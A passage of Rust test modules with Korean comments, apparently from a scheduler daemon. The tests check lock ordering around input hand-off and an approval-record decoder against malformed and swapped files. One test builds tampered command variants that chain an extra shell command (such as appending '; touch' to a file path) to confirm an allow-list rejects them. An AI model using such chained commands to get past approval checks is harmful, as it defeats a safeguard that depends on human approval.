        assert_eq!(s.input_gen.load(Ordering::Acquire), gen0, "게이트를 쥔 동안 세대가 올랐다");
        // 인계(`try_send`) 자체가 게이트 **안**이다 — 게이트를 쥔 동안에는 writer 가 push 본문을 집은 적도 없다(인계를 게이트 앞에서 하고 계상만 안에서 하면 적색).
        assert!(s.inject_track.last_body().is_none(), "게이트를 쥔 동안 인계가 나갔다 — 인계가 게이트 밖이다");
        drop(gate);
        let got = pusher.join().expect("push 스레드").expect("인계");
        // ★(0.14.52 · S-a C6a) The count is settled after the written Return (test-only synchronous settle on the pusher thread).
        assert!(got.request.is_settled(), "settlement did not run");
        let evs = events(&d, "schedule.push_cleared_pending");
        assert_eq!(evs.len(), 1, "{evs:?}");
        assert_eq!(evs[0]["payload"]["prev_bytes"], json!(3), "직접 send 의 계수까지 제출로 계상한다");
        assert_eq!(evs[0]["payload"]["prev_human_bytes"], json!(0));
        assert_eq!(counts(&s), (0, 0));
        assert!(s.input_gen.load(Ordering::Acquire) > gen0);
        done(&s);
    }

    /// [C8 소스 핀 · ★(0.14.52 · S-a C6a) rewritten] The hand-off (`try_send`) and the capture of the input generation share ONE
    /// `input_gate` critical section in `inject_on` (order: ledger pre-record -> knob -> gate -> generation -> hand-off -> release);
    /// the count reset (`set_pending_input(0)`) moved to the settlement after the written Return, behind the generation compare.
    /// Inside every gate: no ledger I/O, no journal/proof lookup, no event, no other lock than the leaf `pending_input`.
    /// The file now takes `input_gate` in three places: `inject_on` (caller side) and the two settlement helpers, which run on the
    /// seat's writer thread - nobody holding the gate waits for that writer (`try_send` only), so no re-entrancy or cycle.
    #[test]
    fn c8_inject_on_handoff_and_accounting_share_one_input_gate_source_pin() {
        let src = include_str!("schedule.rs");
        let prod = &src[..src.find("\n#[cfg(test)]\nmod tests {").expect("테스트 모듈 앵커 소실")];
        let strip = |body: &str| -> String {
            body.lines().filter(|l| !l.trim_start().starts_with("//")).collect::<Vec<_>>().join("\n")
        };
        let func = |name: &str| -> String {
            let at = prod.find(name).unwrap_or_else(|| panic!("{name} 소실"));
            let end = if name.starts_with("    ") { "\n    }\n" } else { "\n}\n" };
            strip(&prod[at..at + prod[at..].find(end).expect("함수 끝")])
        };
        let code = func("\nfn inject_on(");
        let ledger = code.find("record_audited(").expect("원장 선기록");
        let knob = code.find("schedule_push_counts_submit()").expect("노브");
        let gate = code.find("input_gate.lock()").expect("게이트");
        let gen = code.find("input_gen.load(").expect("세대 포착");
        let send = code.find(".try_send(").expect("인계");
        let release = code.find("drop(gate)").expect("게이트 해제");
        assert!(
            ledger < knob && knob < gate && gate < gen && gen < send && send < release,
            "순서가 깨졌다: 원장 {ledger} · 노브 {knob} · 게이트 {gate} · 세대 {gen} · 인계 {send} · 해제 {release}"
        );
        let inside = &code[gate..release];
        for banned in [
            "record_audited(", "bus.publish", "pending_queue", "surfaces.lock", "roles.lock", "parser.lock", "agent_meta.lock",
            "last_human_input", "queue_blocked", "agent_journal(", "agent_proof(", "set_pending_input",
        ] {
            assert!(!inside.contains(banned), "게이트 안에서 `{banned}` 를 쓴다(락 계약 위반)");
        }
        assert_eq!(inside.matches(".lock()").count(), 1, "인계 게이트 안의 락은 input_gate 자신뿐이다: {inside}");
        // The reset: only in the settlement, after the gate and the generation compare.
        let reset = func("    fn reset_submitted_line(");
        let (g, cmp, zero) = (
            reset.find("input_gate.lock()").expect("정산 게이트"),
            reset.find("!= self.gen_at_handoff").expect("세대 대조"),
            reset.find("set_pending_input(0)").expect("계상"),
        );
        assert!(g < cmp && cmp < zero, "정산 계상이 게이트·세대 대조 앞에 있다");
        for banned in ["record_audited(", "bus.publish", "pending_queue", "surfaces.lock", "roles.lock"] {
            assert!(!reset.contains(banned), "정산 게이트 안에서 `{banned}` 를 쓴다");
        }
        assert_eq!(reset.matches(".lock()").count(), 2, "정산 게이트 안의 락은 input_gate 와 pending_input(leaf) 둘뿐이다");
        let prod_code = strip(prod);
        assert_eq!(prod_code.matches("set_pending_input(0)").count(), 1, "계수 0 계상은 정산 한 곳뿐이다(인계 시점 계상 금지)");
        assert_eq!(prod_code.matches("input_gate.lock()").count(), 3, "input_gate: inject_on + 정산 둘(writer 스레드)");
        // 호출부: 판정(H0) 뒤에 인계 · 이벤트는 정산이 낸다.
        let dp = func("\nfn deliver_push_with(");
        assert!(
            dp.find("machine_direct_hold(").expect("H0 판정") < dp.find("inject_on(daemon, &surface, text, Some(origin), d9)?").expect("인계 호출"),
            "판정이 인계 뒤로 갔다"
        );
        assert!(!dp.contains("note_push_cleared_pending("), "계상 이벤트가 인계 시점에 다시 났다");
        assert!(prod.contains("note_push_cleared_pending(&daemon, &s, &job_id, cleared)"), "정산의 이벤트 배선 소실");
    }
}

#[cfg(test)]
mod b_textcmd_retired_gate {
    use super::tests::test_daemon;
    use super::*;
    use crate::approval::{self, ApprovalRecord};
    use serde_json::Value;
    use std::sync::atomic::{AtomicU64, Ordering};

    fn unique(tag: &str) -> String {
        static SEQ: AtomicU64 = AtomicU64::new(0);
        format!(
            "b-textcmd-{tag}-{}-{}-{}",
            std::process::id(),
            now_epoch().to_bits(),
            SEQ.fetch_add(1, Ordering::Relaxed)
        )
    }

    fn seed_jobs() -> Vec<Value> {
        let seed: Value =
            serde_json::from_str(include_str!("../../../cysjavis-pack/schedule.json"))
                .expect("seed schedule.json 파싱");
        seed["jobs"].as_array().expect("seed jobs 배열").clone()
    }

    fn retired_seed_texts() -> Vec<(String, String)> {
        let jobs = seed_jobs();
        ["fleet-adoption-cost-digest", "content-channel-health-watch"]
            .into_iter()
            .map(|id| {
                let cmd = jobs
                    .iter()
                    .find(|j| j["id"].as_str() == Some(id))
                    .and_then(|j| j["text_command"].as_str())
                    .unwrap_or_else(|| panic!("seed '{id}' text_command 부재"));
                (id.to_string(), cmd.to_string())
            })
            .collect()
    }

    struct TempRoot(PathBuf);

    impl TempRoot {
        fn new(tag: &str) -> Self {
            let path = std::env::temp_dir().join(unique(tag));
            std::fs::create_dir(&path).expect("빈 시험 루트 생성");
            Self(path)
        }
    }

    impl Drop for TempRoot {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    // PACK_ENV_LOCK → with_store_root → 이 가드 순서: 시크릿 환경값을 복원한 뒤 루트를 푼다.
    struct WithoutSecretEnv(Option<std::ffi::OsString>);

    impl WithoutSecretEnv {
        fn new() -> Self {
            let old = std::env::var_os("CYS_APPROVAL_SECRET_B64");
            std::env::remove_var("CYS_APPROVAL_SECRET_B64");
            Self(old)
        }
    }

    impl Drop for WithoutSecretEnv {
        fn drop(&mut self) {
            match &self.0 {
                Some(old) => std::env::set_var("CYS_APPROVAL_SECRET_B64", old),
                None => std::env::remove_var("CYS_APPROVAL_SECRET_B64"),
            }
        }
    }

    struct AfterFirstTtlRead;

    impl AfterFirstTtlRead {
        fn new(hook: impl FnMut() + Send + 'static) -> Self {
            let mut slot = TEST_AFTER_FIRST_TTL_READ.lock().unwrap_or_else(|e| e.into_inner());
            assert!(slot.is_none(), "이전 TTL 판독 훅이 남았다");
            *slot = Some(Box::new(hook));
            Self
        }
    }

    impl Drop for AfterFirstTtlRead {
        fn drop(&mut self) {
            *TEST_AFTER_FIRST_TTL_READ.lock().unwrap_or_else(|e| e.into_inner()) = None;
        }
    }

    // 원래 id·my-renamed-job 행렬은 같은 id를 반복한다. 해당 칸만 비우고 패닉 때도 복원한다.
    struct IsolatedResult {
        id: String,
        previous: Option<JobResultEntry>,
    }

    impl IsolatedResult {
        fn new(id: &str) -> Self {
            let previous = job_result_ledger()
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .entries
                .remove(id);
            Self { id: id.to_string(), previous }
        }
    }

    impl Drop for IsolatedResult {
        fn drop(&mut self) {
            let mut ledger = job_result_ledger().lock().unwrap_or_else(|e| e.into_inner());
            ledger.entries.remove(&self.id);
            if let Some(previous) = self.previous.take() {
                ledger.entries.insert(self.id.clone(), previous);
            }
        }
    }

    fn text_job(id: &str, cmd: &str, action: &str) -> Job {
        serde_json::from_value(json!({
            "id": id, "action": action, "to": "master", "text_command": cmd
        }))
        .expect("text_command 시험 잡")
    }

    // 호출자는 반드시 with_store_root 가드를 보유한다. status()의 실제 팩 읽기는 피한다.
    async fn fire_observed(job: Job) -> (JobResultEntry, Vec<Value>) {
        assert!(
            !is_trusted_builtin_text_command(job.text_command.as_deref().expect("text_command")),
            "시험 입력이 내장 신뢰 문구가 됐다 — 셸 실행 전에 중단: {}",
            job.id
        );
        let daemon = test_daemon();
        let _daemon_dir = TempRoot(daemon.socket_path.parent().expect("임시 소켓 부모").to_path_buf());
        let _result = IsolatedResult::new(&job.id);
        let id = job.id.clone();
        let after = daemon.bus.latest_seq();
        fire(Arc::clone(&daemon), job).await;
        let result = job_result_ledger()
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .get(&id)
            .cloned()
            .unwrap_or_else(|| panic!("'{id}' 발화 결과 부재"));
        let events = daemon.bus.replay_after(after);
        // 좌석을 만들지 않는 fixture: 셸·PTY 없이 승인 거부 경로만 발화한다.
        assert!(daemon.surfaces.lock().unwrap().is_empty(), "'{id}'가 좌석을 만들었다");
        drop(daemon);
        (result, events)
    }

    fn event_counts(events: &[Value], id: &str) -> [usize; 3] {
        ["schedule.skipped", "schedule.error", "schedule.fired"].map(|name| {
            events
                .iter()
                .filter(|e| {
                    e["name"].as_str() == Some(name)
                        && e["payload"]["job_id"].as_str() == Some(id)
                })
                .count()
        })
    }

    fn matching_record(cmd: &str, cwd: Option<&str>) -> ApprovalRecord {
        // approval::tests::rec/rec_ttl은 private이므로 같은 공개 필드·sign 패턴을 쓴다.
        ApprovalRecord {
            version: 1,
            id: unique("approval"),
            command_prefix: approval::tokenize(cmd).expect("시드 명령 토큰화"),
            cwd: approval::normalize_cwd(cwd),
            environment: Vec::new(),
            created_at: 1000.0,
            updated_at: 1000.0,
            expires_at: None,
            signature: String::new(),
        }
    }

    // ★F3(BR2-F1): 원자료 판독이 받아들이는 범위는 승인 경로의 typed 디코더(`ApprovalRecord`)가 받아들이는 범위의 부분집합이다 —
    // 필수 필드가 빠진 레코드는 접두만 맞아도 「흔적 없음」이 아니라 판독 불능(Err)이다.
    fn full_record_json(cmd: &str, empty_prefix: bool) -> Value {
        let mut r = matching_record(cmd, None);
        if empty_prefix {
            r.command_prefix = Vec::new();
        }
        serde_json::to_value(&r).expect("레코드 직렬화")
    }

    #[test]
    fn approval_raw_has_prefix_trace_cases() {
        let toks = vec!["python3".to_string(), "job.py".to_string()];
        let py = full_record_json("python3 job.py", false);
        let echo = full_record_json("echo hi", false);
        let bytes = |v: Value| Some(serde_json::to_vec(&v).expect("검체 직렬화"));
        let cases: Vec<(&str, Option<Vec<u8>>, Result<bool, ()>)> = vec![
            ("absent", None, Ok(false)),
            ("empty", Some(b"".to_vec()), Ok(false)),
            ("whitespace", Some(b" \t\r\n".to_vec()), Ok(false)),
            ("empty-records", Some(br#"{"records":[]}"#.to_vec()), Ok(false)),
            ("array-match", bytes(json!([py.clone()])), Ok(true)),
            ("object-match", bytes(json!({"records": [py.clone()]})), Ok(true)),
            ("object-mismatch", bytes(json!({"records": [echo.clone()]})), Ok(false)),
            ("match-then-mismatch", bytes(json!([py.clone(), echo.clone()])), Ok(true)),
            ("empty-prefix", bytes(json!({"records": [full_record_json("python3 job.py", true)]})), Ok(false)),
            ("broken-json", Some(b"{broken-json".to_vec()), Err(())),
            ("invalid-utf8", Some(b"\xff".to_vec()), Err(())),
            ("records-object", Some(br#"{"records":{}}"#.to_vec()), Err(())),
            ("records-missing", Some(b"{}".to_vec()), Err(())),
            ("non-object-record", Some(b"[null]".to_vec()), Err(())),
            ("prefix-missing", Some(br#"{"records":[{}]}"#.to_vec()), Err(())),
            ("prefix-not-array", Some(br#"[{"command_prefix":"python3"}]"#.to_vec()), Err(())),
            ("prefix-mixed-types", Some(br#"[{"command_prefix":["python3","job.py",3]}]"#.to_vec()), Err(())),
            ("match-then-malformed", bytes(json!([py.clone(), {}])), Err(())),
            // BR2-F1: 접두만 있는 불완전 레코드(필수 필드 없음)는 typed 디코더가 거부한다 — 흔적 없음으로 받으면 안 된다.
            ("incomplete-mismatch", Some(br#"{"records":[{"command_prefix":["echo"]}]}"#.to_vec()), Err(())),
            ("incomplete-match", Some(br#"[{"command_prefix":["python3"]}]"#.to_vec()), Err(())),
            ("missing-signature", {
                let mut v = py.clone();
                v.as_object_mut().expect("레코드 객체").remove("signature");
                bytes(json!([v]))
            }, Err(())),
            ("wrong-type-created_at", {
                let mut v = py.clone();
                v["created_at"] = json!("x");
                bytes(json!([v]))
            }, Err(())),
        ];
        for (case, raw, expected) in &cases {
            assert_eq!(approval_raw_has_prefix_trace(raw.as_deref(), &toks), *expected, "{case}");
        }
    }

    // raw 수용 ⊆ typed 수용: 원자료 판독이 Ok 인 모든 검체를 승인 경로의 읽기(`try_load_records`)도 받아들인다.
    #[test]
    fn approval_raw_acceptance_is_a_subset_of_the_typed_decoder() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let root = TempRoot::new("raw-subset-of-typed");
        let _store = approval::tests::with_store_root(&root.0);
        let cys = root.0.join(".cys");
        std::fs::create_dir(&cys).expect("시험 승인 디렉터리");
        let main_path = cys.join("approvals.json");
        let toks = vec!["python3".to_string(), "job.py".to_string()];
        let py = full_record_json("python3 job.py", false);
        let mut corpus: Vec<Vec<u8>> = vec![
            b"".to_vec(), b"  ".to_vec(), b"{}".to_vec(), b"[]".to_vec(), b"null".to_vec(), b"[null]".to_vec(), b"{broken".to_vec(),
            br#"{"records":[]}"#.to_vec(), br#"{"records":{}}"#.to_vec(), br#"{"records":[{}]}"#.to_vec(),
            br#"{"records":[{"command_prefix":["echo"]}]}"#.to_vec(), br#"[{"command_prefix":["python3"]}]"#.to_vec(),
            br#"[{"command_prefix":["python3"],"cwd":null}]"#.to_vec(),
            serde_json::to_vec(&json!([py])).unwrap(), serde_json::to_vec(&json!({"records": [py]})).unwrap(),
            serde_json::to_vec(&json!({"records": [full_record_json("echo hi", false), {"command_prefix": ["echo"]}]})).unwrap(),
            serde_json::to_vec(&json!({"records": [full_record_json("python3 job.py", true)]})).unwrap(),
        ];
        // 필드 하나씩 빼거나 타입을 바꾼 변형
        for key in ["version", "id", "command_prefix", "cwd", "environment", "created_at", "updated_at", "signature"] {
            let mut v = py.clone();
            v.as_object_mut().expect("레코드 객체").remove(key);
            corpus.push(serde_json::to_vec(&json!([v])).unwrap());
            let mut w = py.clone();
            w[key] = json!(true);
            corpus.push(serde_json::to_vec(&json!({"records": [w]})).unwrap());
        }
        for (n, raw) in corpus.iter().enumerate() {
            std::fs::write(&main_path, raw).expect("검체 기록");
            let raw_ok = approval_raw_has_prefix_trace(Some(raw), &toks).is_ok();
            let typed_ok = approval::try_load_records().is_ok();
            assert!(!raw_ok || typed_ok, "검체 {n}: 원자료 판독은 받았는데 typed 디코더는 거부한다: {}", String::from_utf8_lossy(raw));
        }
    }

    // ── F7 (0.14.50): 승인 저장소 디코더는 하나다 ─────────────────────────────────────────────
    // 알려진 필드가 두 번 나오는 레코드: typed 로더(`from_str::<Vec<ApprovalRecord>>`)는 거부하고,
    // 일반 값(Value)을 거친 경로는 한쪽 값만 남겨 받아들인다. `key` 의 첫 출현을 맨 앞에 하나 더 붙인다.
    fn with_duplicate_key(record: &Value, key: &str, extra: &str) -> String {
        let s = serde_json::to_string(record).expect("레코드 직렬화");
        format!("{{\"{key}\":{extra},{}", &s[1..])
    }

    /// 21행 검체: (이름, 바이트, 승인 로더가 거부하는가). 로더 열은 태그 코드에서 실측해 고정했다.
    fn approval_store_rows() -> Vec<(&'static str, Vec<u8>, bool)> {
        let py = full_record_json("python3 job.py", false);
        let echo = full_record_json("echo hi", false);
        let one = |v: &Value| serde_json::to_string(&json!([v])).unwrap().into_bytes();
        let obj = |v: &Value| serde_json::to_string(&json!({"records": [v]})).unwrap().into_bytes();
        let dup_id = with_duplicate_key(&echo, "id", "\"dup-id\"");
        let dup_unknown = with_duplicate_key(&echo, "zzz_unknown", "1").replacen("\"zzz_unknown\":1,", "\"zzz_unknown\":1,\"zzz_unknown\":2,", 1);
        let mut missing = py.clone();
        missing.as_object_mut().expect("레코드 객체").remove("signature");
        let mut wrong = py.clone();
        wrong["created_at"] = json!("x");
        vec![
            ("empty", b"".to_vec(), false),
            ("blank", b" \t\r\n".to_vec(), false),
            ("bare-empty", b"[]".to_vec(), false),
            ("obj-empty", br#"{"records":[]}"#.to_vec(), false),
            ("obj-no-records", b"{}".to_vec(), true),
            ("null", b"null".to_vec(), true),
            ("broken", b"{broken".to_vec(), true),
            ("not-utf8", b"\xff".to_vec(), true),
            ("obj-records-not-array", br#"{"records":{}}"#.to_vec(), true),
            ("bare-null-item", b"[null]".to_vec(), true),
            ("bare-normal-other", one(&echo), false),
            ("obj-normal-other", obj(&echo), false),
            ("bare-normal-match", one(&py), false),
            ("obj-normal-match", obj(&py), false),
            ("bare-missing-field", one(&missing), true),
            ("obj-missing-field", obj(&missing), true),
            ("bare-wrong-type", one(&wrong), true),
            ("bare-dup-unknown", format!("[{dup_unknown}]").into_bytes(), false),
            ("bare-dup-known-field", format!("[{dup_id}]").into_bytes(), true),
            ("obj-dup-known-field", format!("{{\"records\":[{dup_id}]}}").into_bytes(), false),
            ("obj-dup-records-key", format!("{{\"records\":[],\"records\":[{}]}}", serde_json::to_string(&echo).unwrap()).into_bytes(), false),
        ]
    }

    // 로더 열 고정: 이 시험은 추출 전(태그 코드)에도 후에도 초록이어야 한다 — 로더 동작 불변의 증거(조건 6).
    #[test]
    fn f7_loader_outcome_per_row_is_pinned() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let root = TempRoot::new("f7-loader-pinned");
        let _store = approval::tests::with_store_root(&root.0);
        let cys = root.0.join(".cys");
        std::fs::create_dir(&cys).expect("시험 승인 디렉터리");
        let rows = approval_store_rows();
        assert_eq!(rows.len(), 21, "검체 21행");
        let mut wrong = Vec::new();
        for (name, raw, loader_err) in &rows {
            std::fs::write(cys.join("approvals.json"), raw).expect("검체 기록");
            if approval::try_load_records().is_err() != *loader_err {
                wrong.push(*name);
            }
        }
        assert!(wrong.is_empty(), "로더 결과가 고정 열과 다르다: {wrong:?}");
    }

    // 설계 시험 2 + 조건 6: 같은 바이트에 대해 흔적 검사는 로더가 거부할 때, 그때만 오류다(양방향).
    #[test]
    fn f7_raw_check_and_loader_agree_on_every_row() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let root = TempRoot::new("f7-parity");
        let _store = approval::tests::with_store_root(&root.0);
        let cys = root.0.join(".cys");
        std::fs::create_dir(&cys).expect("시험 승인 디렉터리");
        let toks = vec!["python3".to_string(), "job.py".to_string()];
        let mut disagree = Vec::new();
        for (name, raw, _) in approval_store_rows() {
            std::fs::write(cys.join("approvals.json"), &raw).expect("검체 기록");
            let loader_err = approval::try_load_records().is_err();
            let check_err = approval_raw_has_prefix_trace(Some(&raw), &toks).is_err();
            if loader_err != check_err {
                disagree.push(format!("{name}(loader_err={loader_err}, check_err={check_err})"));
            }
        }
        assert!(disagree.is_empty(), "흔적 검사와 로더가 갈린다: {disagree:?}");
    }

    // 설계 시험 1: 알려진 필드(id)가 두 번 나오는 완전한 레코드가 든 bare 배열 — 접두가 맞지 않아도 오류여야 한다.
    #[test]
    fn f7_duplicate_known_field_in_bare_array_is_an_error_not_no_trace() {
        let toks = vec!["python3".to_string(), "job.py".to_string()];
        let echo = full_record_json("echo hi", false);
        let raw = format!("[{}]", with_duplicate_key(&echo, "id", "\"dup-id\"")).into_bytes();
        assert_eq!(approval_raw_has_prefix_trace(Some(&raw), &toks), Err(()));
    }

    // 설계 시험 3: 구조 검사(typed 읽기) 뒤 main 이 id 중복 레코드 bare 배열로 한 번 교체돼도 건너뛰지 않는다(오류 유지).
    #[test]
    fn f7_retired_gate_does_not_skip_when_main_is_replaced_by_duplicate_field_bytes() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let root = TempRoot::new("f7-gate-sequence");
        let _store = approval::tests::with_store_root(&root.0);
        let _env = WithoutSecretEnv::new();
        let cys = root.0.join(".cys");
        std::fs::create_dir(&cys).expect("시험 승인 디렉터리");
        let _secret = approval::signing_secret().expect("시험 루트 시크릿");
        let (_, cmd) = retired_seed_texts().into_iter().next().expect("은퇴 시드 문구");
        let ttl_path = cys.join("approvals-ttl.json");
        let main_path = cys.join("approvals.json");
        let mut old = matching_record(&cmd, None);
        old.expires_at = Some(1.0);
        std::fs::write(&ttl_path, br#"{"records":[]}"#).expect("빈 TTL 저장소");
        std::fs::write(&main_path, serde_json::to_vec(&json!({"records": [old]})).unwrap()).expect("만료 레코드가 든 main");
        let dup = format!("[{}]", with_duplicate_key(&full_record_json("echo hi", false), "id", "\"dup-id\"")).into_bytes();
        let (swap_tmp, swap_to) = (cys.join("approvals.json.swap"), main_path.clone());
        let hook_calls = Arc::new(AtomicU64::new(0));
        let calls = Arc::clone(&hook_calls);
        let _hook = AfterFirstTtlRead::new(move || {
            calls.fetch_add(1, Ordering::Relaxed);
            std::fs::write(&swap_tmp, &dup).expect("중복 필드 임시 파일");
            std::fs::rename(&swap_tmp, &swap_to).expect("main 원자 교체");
        });
        assert!(!retired_text_command_confirmed_unapproved(&cmd), "id 중복 레코드로 바뀐 main 을 흔적 없음으로 받아 건너뛴다");
        assert_eq!(hook_calls.load(Ordering::Relaxed), 1, "첫 TTL 판독 뒤 교체 훅 실행 전제");
    }

    #[test]
    fn approval_store_raw_paths_match_where_approval_saves() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let root = TempRoot::new("approval-raw-paths");
        let _store = approval::tests::with_store_root(&root.0);
        let mut plain = matching_record("printf plain", None);
        plain.id = "raw-path-plain-id".to_string();
        let mut ttl = matching_record("printf ttl", None);
        ttl.id = "raw-path-ttl-id".to_string();
        ttl.expires_at = Some(4_102_444_800.0);
        approval::save_records(&[plain.clone(), ttl.clone()]).expect("경로 묶음 승인 저장");
        let (ttl_path, main_path) = approval_store_raw_paths();
        for (path, record) in [(ttl_path, ttl), (main_path, plain)] {
            assert!(path.is_file(), "승인 저장 경로에 파일이 없다: {}", path.display());
            let raw = std::fs::read_to_string(&path).expect("저장한 승인 원자료 읽기");
            assert!(raw.contains(&record.id), "{}: 레코드 {} 부재", path.display(), record.id);
        }
    }

    #[test]
    fn retired_gate_survives_migration_between_store_reads() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let root = TempRoot::new("migration-between-store-reads");
        let _store = approval::tests::with_store_root(&root.0);
        let _env = WithoutSecretEnv::new();
        let cys = root.0.join(".cys");
        std::fs::create_dir(&cys).expect("시험 승인 디렉터리");
        let secret = approval::signing_secret().expect("시험 루트 시크릿");
        let (_, cmd) = retired_seed_texts().into_iter().next().expect("은퇴 시드 문구");
        let cwd = std::env::current_dir().expect("현재 폴더").to_string_lossy().to_string();
        let mut record = matching_record(&cmd, Some(&cwd));
        record.expires_at = Some(4_102_444_800.0);
        record.sign(&secret);
        assert!(record.has_valid_signature(&secret), "이주할 승인 유효 서명 전제");
        assert!(!record.is_expired(now_epoch()), "이주할 승인 미만료 전제");
        assert!(record.matches(&cmd, Some(&cwd), &[]), "이주할 승인 명령 일치 전제");
        let raw = serde_json::to_vec(&json!({"records": [record]})).expect("이주할 승인 직렬화");
        let ttl_path = cys.join("approvals-ttl.json");
        let main_path = cys.join("approvals.json");
        std::fs::write(&ttl_path, br#"{"records":[]}"#).expect("빈 TTL 저장소");
        std::fs::write(&main_path, &raw).expect("main 에 TTL 승인 직접 저장");
        let hook_calls = Arc::new(AtomicU64::new(0));
        let calls = Arc::clone(&hook_calls);
        let _hook = AfterFirstTtlRead::new(move || {
            calls.fetch_add(1, Ordering::Relaxed);
            std::fs::write(&ttl_path, &raw).expect("TTL 로 승인 이주");
            std::fs::write(&main_path, br#"{"records":[]}"#).expect("main 에서 이주한 승인 제거");
        });
        assert!(!retired_text_command_confirmed_unapproved(&cmd), "판독 사이 이주를 미승인으로 오인했다");
        assert_eq!(hook_calls.load(Ordering::Relaxed), 1, "첫 TTL 판독 뒤 이주 훅 실행 전제");
        assert!(TEST_AFTER_FIRST_TTL_READ.lock().unwrap_or_else(|e| e.into_inner()).is_none());
        assert!(!retired_text_command_confirmed_unapproved(&cmd), "이주 뒤 TTL 흔적을 놓쳤다");
        assert_eq!(hook_calls.load(Ordering::Relaxed), 1, "훅은 한 번만 실행한다");
    }

    // BR2-F1: 구조(typed)를 검사한 뒤 main 이 「필수 필드가 없는 접두 echo 레코드」로 한 번 원자 교체돼도 건너뛰지 않는다(오류 유지).
    #[test]
    fn retired_gate_does_not_skip_when_a_malformed_record_replaces_the_store_after_the_structure_check() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let root = TempRoot::new("malformed-swap-after-structure-check");
        let _store = approval::tests::with_store_root(&root.0);
        let _env = WithoutSecretEnv::new();
        let cys = root.0.join(".cys");
        std::fs::create_dir(&cys).expect("시험 승인 디렉터리");
        let _secret = approval::signing_secret().expect("시험 루트 시크릿");
        let (_, cmd) = retired_seed_texts().into_iter().next().expect("은퇴 시드 문구");
        let ttl_path = cys.join("approvals-ttl.json");
        let main_path = cys.join("approvals.json");
        let mut old = matching_record(&cmd, None);
        old.expires_at = Some(1.0); // 이미 만료 — 흔적은 있으나 유효 승인은 아니다
        std::fs::write(&ttl_path, br#"{"records":[]}"#).expect("빈 TTL 저장소");
        std::fs::write(&main_path, serde_json::to_vec(&json!({"records": [old]})).unwrap()).expect("만료 레코드가 든 main");
        let (swap_tmp, swap_to) = (cys.join("approvals.json.swap"), main_path.clone());
        let hook_calls = Arc::new(AtomicU64::new(0));
        let calls = Arc::clone(&hook_calls);
        let _hook = AfterFirstTtlRead::new(move || {
            calls.fetch_add(1, Ordering::Relaxed);
            std::fs::write(&swap_tmp, br#"{"records":[{"command_prefix":["echo"]}]}"#).expect("손상 레코드 임시 파일");
            std::fs::rename(&swap_tmp, &swap_to).expect("main 원자 교체");
        });
        assert!(!retired_text_command_confirmed_unapproved(&cmd), "구조 검사 뒤 손상 레코드로 바뀐 main 을 흔적 없음으로 받아 건너뛴다");
        assert_eq!(hook_calls.load(Ordering::Relaxed), 1, "첫 TTL 판독 뒤 교체 훅 실행 전제");
        // 대조군: 같은 손상 파일이 처음부터 있었다면 오류 유지(종전부터)
        assert!(!retired_text_command_confirmed_unapproved(&cmd), "처음부터 손상이면 오류 유지");
    }

    // 마커 유무와 무관하게 시드의 모든 text_command가 신뢰 또는 은퇴 목록에 있어야 한다.
    #[test]
    fn seed_text_command_jobs_are_trusted_builtin_or_retired() {
        let mut untrusted = Vec::new();
        let mut checked = 0;
        for job in seed_jobs() {
            if let Some(cmd) = job.get("text_command") {
                let id = job["id"].as_str().expect("시드 잡 id");
                let cmd = cmd.as_str().unwrap_or_else(|| panic!("'{id}' text_command는 문자열이어야 한다"));
                checked += 1;
                if !(is_trusted_builtin_text_command(cmd) || is_retired_seed_text_command(cmd)) {
                    untrusted.push(id.to_string());
                }
            }
        }
        assert!(checked > 0, "text_command 시드 검사가 공허하다");
        assert!(untrusted.is_empty(), "내장 신뢰도 은퇴 문구도 아닌 시드 text_command 잡 id: {untrusted:?}");
    }

    #[test]
    fn retired_seed_texts_pin_seed_bytes_and_do_not_overlap_builtin() {
        assert_eq!(RETIRED_SEED_TEXT_COMMANDS.len(), 2);
        let jobs = seed_jobs();
        for &(id, cmd) in RETIRED_SEED_TEXT_COMMANDS {
            let seed_cmd = jobs
                .iter()
                .find(|job| job["id"].as_str() == Some(id))
                .and_then(|job| job["text_command"].as_str())
                .unwrap_or_else(|| panic!("시드 '{id}' text_command 부재"));
            assert_eq!(cmd.as_bytes(), seed_cmd.as_bytes(), "'{id}' 시드 바이트");
            assert!(is_retired_seed_text_command(cmd), "'{id}' 은퇴 분류");
            assert!(!is_trusted_builtin_text_command(cmd), "'{id}' 신뢰 목록과 겹침");
        }
    }

    #[test]
    fn retired_seed_text_tampered_variants_are_not_retired() {
        for (seed_id, cmd) in retired_seed_texts() {
            let root = TempRoot::new("retired-variants");
            let marker = root.0.join("must-not-exist");
            let quoted_marker = marker.to_string_lossy().replace('\'', "'\\''");
            let variants = [
                ("prefix", format!("true; {cmd}")),
                ("suffix", format!("{cmd}; touch '{quoted_marker}'")),
                ("leading-space", format!(" {cmd}")),
                ("trailing-space", format!("{cmd} ")),
                ("double-space", cmd.replacen(' ', "  ", 1)),
            ];
            for (variant, changed) in variants {
                assert_ne!(changed, cmd, "{seed_id}/{variant}: 실제 변조 전제");
                assert!(!is_retired_seed_text_command(&changed), "{seed_id}/{variant}");
            }
        }
    }

    #[test]
    fn retired_gate_confirmed_unapproved_implies_text_command_denied() {
        let _lock = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        for (seed_id, cmd) in retired_seed_texts() {
            for case in [
                "unapproved", "broken-ttl", "broken-main", "secret-directory", "expired", "wrong-secret",
                "other-cwd", "other-env", "unnormalized-cwd", "unrelated-record",
                "main-only-trace-masked-by-ttl-id", "empty-records-both-files",
            ] {
                let root = TempRoot::new(case);
                let _store = approval::tests::with_store_root(&root.0);
                let _env = WithoutSecretEnv::new();
                let cys = root.0.join(".cys");
                std::fs::create_dir(&cys).expect("시험 승인 디렉터리");
                match case {
                    "unapproved" => {}
                    "empty-records-both-files" => {
                        for file in ["approvals-ttl.json", "approvals.json"] {
